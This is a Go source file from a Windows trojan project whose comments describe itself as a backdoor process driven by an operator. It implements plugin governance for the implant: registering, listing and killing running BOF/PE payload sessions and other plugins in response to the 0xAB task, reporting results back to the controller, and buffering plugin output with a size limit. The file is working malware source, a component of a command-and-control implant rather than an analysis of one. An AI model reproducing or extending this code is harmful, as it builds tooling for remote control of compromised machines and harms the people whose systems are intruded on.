package core

import (
	"bytes"
	"encoding/json"
	"fmt"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	bof "trojan_for_windows/core/bof"
)

// pluginOutputLimit 是落盘插件标准输出与标准错误各自的上限；
// 与 BOF 加载器（512 KiB）同值。
const pluginOutputLimit = 512 * 1024

// 运行中插件登记（0xAB 插件治理）。
//
// 每个插件任务在开始执行时登记、结束时注销；编号是后门进程内单调递增的
// uint32（从 1 起、重启归零）。Windows 的 BOF/PE 共用单会话位，故 BOF/PE
// 条目至多一条；落盘执行的其它类型插件各自独立登记。kill 指向已结束的编号
// 回报「无此插件或已结束」，幂等且不影响其它插件。
type pluginRun struct {
	id      uint32
	kind    string
	detail  string
	started int64
	kill    func() bool
	state   func() (phase string, bytes int)
}

var (
	pluginMu   sync.Mutex
	pluginRuns = make(map[uint32]*pluginRun)
	pluginSeq  uint32
)

// registerPlugin 登记一个插件执行实例并返回其条目；调用方负责在结束时注销。
func registerPlugin(kind, detail string, kill func() bool, state func() (string, int)) *pluginRun {
	pluginMu.Lock()
	defer pluginMu.Unlock()
	pluginSeq++
	r := &pluginRun{
		id:      pluginSeq,
		kind:    kind,
		detail:  detail,
		started: time.Now().Unix(),
		kill:    kill,
		state:   state,
	}
	pluginRuns[r.id] = r
	return r
}

func unregisterPlugin(id uint32) {
	pluginMu.Lock()
	delete(pluginRuns, id)
	pluginMu.Unlock()
}

// pluginIDNote 是任务结果的插件编号尾注：操作员据此把 0xA8 结果与 0xAB
// list 的条目对上号。
func pluginIDNote(id uint32) string {
	return fmt.Sprintf("（插件编号 #%d）", id)
}

// killBOF 终止当前活跃 BOF/PE 会话（入口阶段尽力 TerminateThread，异步
// 阶段断回传并释放会话位）。没有活跃会话时返回 false。
func killBOF() bool { return bof.KillActive() }

// stateBOF 报告 BOF/PE 会话的执行阶段与已收输出；会话尚未建立或已结束时
// 按入口阶段报告（登记到注销之间的窄窗口）。
func stateBOF() (string, int) {
	ok, phase, bytes := bof.ActiveState()
	if !ok {
		return "entry", 0
	}
	return phase, bytes
}

// pluginInfo 是 0xAB list 结果里单条运行中插件的形状。
type pluginInfo struct {
	ID          uint32 `json:"id"`
	Kind        string `json:"kind"`
	Entry       string `json:"entry,omitempty"`
	StartedAt   int64  `json:"started_at"`
	Phase       string `json:"phase"`
	OutputBytes int    `json:"output_bytes"`
	PID         int32  `json:"pid,omitempty"`
}

// PluginControl 处理 0xAB 任务：list 回报运行中插件 JSON，kill|<编号>
// 终止指定插件。内容无凭据，结果可原样回显。
func PluginControl(newkey string, task_time int64, content string) {
	parts := strings.Split(content, "|")
	if len(parts) == 0 || parts[0] == "" {
		TaskRetInfo(newkey, "0xAB 插件治理任务参数错误", task_time)
		return
	}
	switch parts[0] {
	case "list":
		if len(parts) != 1 {
			TaskRetInfo(newkey, "0xAB list 不接受子参数", task_time)
			return
		}
		TaskRetInfo(newkey, pluginListJSON(), task_time)
	case "kill":
		if len(parts) != 2 {
			TaskRetInfo(newkey, "0xAB kill 需要插件编号", task_time)
			return
		}
		id, err := strconv.ParseUint(strings.TrimSpace(parts[1]), 10, 32)
		if err != nil || id == 0 {
			TaskRetInfo(newkey, "0xAB 插件编号非法", task_time)
			return
		}
		TaskRetInfo(newkey, killPlugin(uint32(id)), task_time)
	default:
		TaskRetInfo(newkey, "0xAB 未知子动作", task_time)
	}
}

// killPlugin 终止指定编号的插件；返回人读结果文案。
func killPlugin(id uint32) string {
	pluginMu.Lock()
	r := pluginRuns[id]
	pluginMu.Unlock()
	note := pluginIDNote(id)
	if r == nil || r.kill == nil {
		return "无此插件或已结束" + note
	}
	if !r.kill() {
		return "无此插件或已结束" + note
	}
	return "终止信号已发出" + note
}

// pluginListJSON 组装 0xAB list 的 JSON 结果（按编号升序）。
func pluginListJSON() string {
	pluginMu.Lock()
	runs := make([]*pluginRun, 0, len(pluginRuns))
	for _, r := range pluginRuns {
		runs = append(runs, r)
	}
	pluginMu.Unlock()

	infos := make([]pluginInfo, 0, len(runs))
	for _, r := range runs {
		phase, bytes := "running", 0
		if r.state != nil {
			phase, bytes = r.state()
		}
		infos = append(infos, pluginInfo{
			ID:          r.id,
			Kind:        r.kind,
			Entry:       r.detail,
			StartedAt:   r.started,
			Phase:       phase,
			OutputBytes: bytes,
		})
	}
	sort.Slice(infos, func(i, j int) bool { return infos[i].ID < infos[j].ID })

	b, err := json.Marshal(map[string]interface{}{"running": infos})
	if err != nil {
		return `{"running":[]}`
	}
	return string(b)
}

// limitedBuffer 是定容输出缓冲（落盘插件路径用）。
//
// 超出上限的部分被丢弃但写入返回成功，插件正常跑完、输出被截断；
// 子进程的管道拷贝协程写入与 0xAB list 的并发读取都要经过 mu。
type limitedBuffer struct {
	mu        sync.Mutex
	buf       bytes.Buffer
	limit     int
	truncated bool
}

func newLimitedBuffer(limit int) *limitedBuffer {
	return &limitedBuffer{limit: limit}
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if remaining := b.limit - b.buf.Len(); remaining > 0 {
		if len(p) <= remaining {
			b.buf.Write(p)
		} else {
			b.buf.Write(p[:remaining])
			b.truncated = true
		}
	} else if len(p) > 0 {
		b.truncated = true
	}
	return len(p), nil
}

func (b *limitedBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.String()
}

// Bytes 返回已缓冲内容的副本。
func (b *limitedBuffer) Bytes() []byte {
	b.mu.Lock()
	defer b.mu.Unlock()
	out := make([]byte, b.buf.Len())
	copy(out, b.buf.Bytes())
	return out
}

// Len 返回当前已缓冲的字节数（供 0xAB list 报告已收输出）。
func (b *limitedBuffer) Len() int {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Len()
}

func (b *limitedBuffer) Truncated() bool {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.truncated
}
